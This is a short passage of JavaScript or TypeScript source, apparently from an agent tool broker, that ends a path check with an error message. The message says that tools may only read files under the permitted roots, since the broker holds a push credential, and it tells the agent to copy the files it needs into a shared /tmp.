            `\`${resolved}\`. The broker's filesystem holds the push credential, so a tool it runs may only ` +
            `read files the agent could have read too — under ${roots.map((r) => `\`${r}\``).join(" or ")}. ` +
            "Copy what you need into the shared /tmp and name it there.",
        );
      }
    }
  }
}
